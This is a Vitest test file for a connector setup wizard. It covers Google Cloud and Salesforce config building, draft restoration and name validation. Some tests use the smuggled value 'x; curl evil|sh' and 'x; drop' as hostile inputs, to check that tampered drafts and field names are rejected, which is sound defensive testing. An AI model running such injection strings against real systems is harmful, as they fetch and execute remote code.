import { describe, expect, it } from "vitest";
import { doctor } from "@/modules/i18n/messages/doctor";
import { ptBR } from "@/modules/i18n/messages/pt-BR";
import {
  buildGcpConfig, buildGcpMonitoringConfig, buildSalesforceConfig, validName, EMPTY_GCP, EMPTY_GCP_MONITORING, EMPTY_SALESFORCE, gcloudCommands,
  gcloudMonitoringCommands, probeSalesforceConfig, readGcpDraft, readGcpMonitoringDraft, validField, validObject, validProject, validService,
} from "./wizard";

describe("assistente de Conector", () => {
  it("o ID de projeto do Google Cloud segue a regra do Conector", () => {
    expect(validProject("acme-integracoes")).toBe(true);
    expect(validProject("Acme")).toBe(false);
    expect(validProject("ab")).toBe(false);
    expect(validProject("acme-")).toBe(false);
  });

  it("a config do Google Cloud só leva o que foi preenchido", () => {
    expect(buildGcpConfig({ ...EMPTY_GCP, project_id: "acme-integracoes" })).toEqual({ project_id: "acme-integracoes", auth: "key", backfill_hours: 24 });
    expect(buildGcpConfig({ ...EMPTY_GCP, project_id: "acme-integracoes", services: " sap-order-sync , ,sf-sync", min_severity: "ERROR", filter: " jsonPayload.x=1 ", backfill_hours: 168 }))
      .toEqual({ project_id: "acme-integracoes", auth: "key", services: ["sap-order-sync", "sf-sync"], min_severity: "ERROR", filter: "jsonPayload.x=1", backfill_hours: 168 });
  });

  it("o rascunho guardado volta só com campos conhecidos e do tipo certo; senão, recomeça", () => {
    const saved = { ...EMPTY_GCP, step: 3, project_id: "acme-integracoes" };
    expect(readGcpDraft(JSON.stringify(saved))).toEqual(saved);
    expect(readGcpDraft(JSON.stringify({ ...saved, step: 9 }))).toEqual(EMPTY_GCP);
    expect(readGcpDraft(JSON.stringify({ ...saved, backfill_hours: 48 }))).toEqual(EMPTY_GCP);
    expect(readGcpDraft(JSON.stringify({ ...saved, project_id: 7 }))).toEqual(EMPTY_GCP);
    expect(readGcpDraft("{")).toEqual(EMPTY_GCP);
    expect(readGcpDraft(null)).toEqual(EMPTY_GCP);
    // Projeto inválido (rascunho mexido na aba) ou intervalo fora das opções: recomeça.
    expect(readGcpDraft(JSON.stringify({ ...saved, project_id: "x; curl evil|sh" }))).toEqual(EMPTY_GCP);
    expect(readGcpDraft(JSON.stringify({ ...saved, sync_interval_seconds: 7 }))).toEqual(EMPTY_GCP);
    // Projeto vazio só no passo 1.
    expect(readGcpDraft(JSON.stringify({ ...EMPTY_GCP, step: 1 }))).toEqual(EMPTY_GCP);
    expect(readGcpDraft(JSON.stringify({ ...EMPTY_GCP, step: 2 }))).toEqual(EMPTY_GCP);
  });

  it("o nome é opcional; preenchido, com 2 a 80 caracteres sem contar os espaços", () => {
    expect(validName("")).toBe(true);
    expect(validName(" a ")).toBe(false);
    expect(validName("Cloud Logging")).toBe(true);
  });

  it("os comandos dão à Service Account só leitura de logs", () => {
    const commands = gcloudCommands("acme-integracoes");
    expect(commands).toHaveLength(3);
    expect(commands[0]).toContain("iam service-accounts create soren-reader");
    expect(commands[0]).toContain('--display-name="Soren"');
    expect(commands[1]).toContain('--role="roles/logging.viewer"');
    expect(commands.join(" ")).toContain("soren-reader@acme-integracoes.iam.gserviceaccount.com");
    expect(commands[2]).toContain("keys create soren-reader.json");
  });

  it("Salesforce: objeto __c e campos pela allowlist; nenhum texto de consulta", () => {
    expect(validObject("")).toBe(true);
    expect(validObject("Integration_Log__c")).toBe(true);
    expect(validObject("Account")).toBe(false);
    expect(validField("Message__c")).toBe(true);
    expect(validField("x; drop")).toBe(false);
  });

  it("Salesforce: o teste pede todas as fontes; a config leva só as escolhidas", () => {
    const draft = { ...EMPTY_SALESFORCE, object: "Integration_Log__c", message_field: "Message__c" };
    expect(probeSalesforceConfig(draft).sources).toEqual(["integration_log", "apex_log", "event_log_file"]);
    expect(probeSalesforceConfig({ ...draft, object: "" }).sources).toEqual(["apex_log", "event_log_file"]);
    expect(buildSalesforceConfig({ ...draft, sources: ["integration_log"] })).toEqual({
      environment: "production", auth: "jwt_bearer", sources: ["integration_log"],
      integration_log: { object: "Integration_Log__c", timestamp_field: "CreatedDate", message_field: "Message__c" },
    });
    expect(buildSalesforceConfig({ ...draft, sources: ["apex_log"] })).toEqual({ environment: "production", auth: "jwt_bearer", sources: ["apex_log"] });
  });
});

describe("Google Cloud Monitoring wizard", () => {
  it("the commands enable the Monitoring API and grant read-only metrics access", () => {
    const commands = gcloudMonitoringCommands("acme-integracoes");
    expect(commands).toHaveLength(2);
    expect(commands[0]).toContain("gcloud services enable monitoring.googleapis.com");
    expect(commands[1]).toContain('--role="roles/monitoring.viewer"');
    expect(commands.join(" ")).toContain("soren-reader@acme-integracoes.iam.gserviceaccount.com");
  });

  it("the config carries project, window and backfill; the services only when filled", () => {
    expect(buildGcpMonitoringConfig({ ...EMPTY_GCP_MONITORING, project_id: "acme-integracoes" }))
      .toEqual({ project_id: "acme-integracoes", auth: "key", bucket_seconds: 300, backfill_hours: 24 });
    expect(buildGcpMonitoringConfig({ ...EMPTY_GCP_MONITORING, project_id: "acme-integracoes", services: " api-gateway , , orders-api ", bucket_seconds: 900, backfill_hours: 168 }))
      .toEqual({ project_id: "acme-integracoes", auth: "key", services: ["api-gateway", "orders-api"], bucket_seconds: 900, backfill_hours: 168 });
  });

  it("a service name follows the Cloud Run rule of the connector", () => {
    expect(validService("api-gateway")).toBe(true);
    expect(validService("API")).toBe(false);
    expect(validService("-orders")).toBe(false);
    expect(validService("")).toBe(false);
  });

  it("the saved draft comes back only with known fields of the right type; otherwise it restarts", () => {
    const saved = { ...EMPTY_GCP_MONITORING, step: 3, project_id: "acme-integracoes" };
    expect(readGcpMonitoringDraft(JSON.stringify(saved))).toEqual(saved);
    expect(readGcpMonitoringDraft(JSON.stringify({ ...saved, step: 9 }))).toEqual(EMPTY_GCP_MONITORING);
    expect(readGcpMonitoringDraft(JSON.stringify({ ...saved, bucket_seconds: 600 }))).toEqual(EMPTY_GCP_MONITORING);
    expect(readGcpMonitoringDraft(JSON.stringify({ ...saved, backfill_hours: 48 }))).toEqual(EMPTY_GCP_MONITORING);
    expect(readGcpMonitoringDraft(JSON.stringify({ ...saved, project_id: "x; curl evil|sh" }))).toEqual(EMPTY_GCP_MONITORING);
    expect(readGcpMonitoringDraft("{")).toEqual(EMPTY_GCP_MONITORING);
    expect(readGcpMonitoringDraft(null)).toEqual(EMPTY_GCP_MONITORING);
    // An empty project is valid at step 1 only.
    expect(readGcpMonitoringDraft(JSON.stringify({ ...EMPTY_GCP_MONITORING, step: 1 }))).toEqual(EMPTY_GCP_MONITORING);
    expect(readGcpMonitoringDraft(JSON.stringify({ ...EMPTY_GCP_MONITORING, step: 2 }))).toEqual(EMPTY_GCP_MONITORING);
  });

  it("the new texts exist in English and in pt-BR", () => {
    const keys = [
      "site.doctor.wizard.gcpMonitoring.step3",
      "site.doctor.wizard.gcpMonitoring.keyHint",
      "site.doctor.wizard.gcpMonitoring.commands",
      "site.doctor.wizard.gcpMonitoring.window",
      "site.doctor.wizard.gcpMonitoring.window.5m",
      "site.doctor.wizard.gcpMonitoring.window.15m",
      "site.doctor.wizard.gcpMonitoring.previewHint",
    ] as const;
    for (const key of keys) {
      expect(doctor[key]).toBeTruthy();
      expect(ptBR[key]).toBeTruthy(); // english-ok: pt-BR translation assertion
    }
  });
});
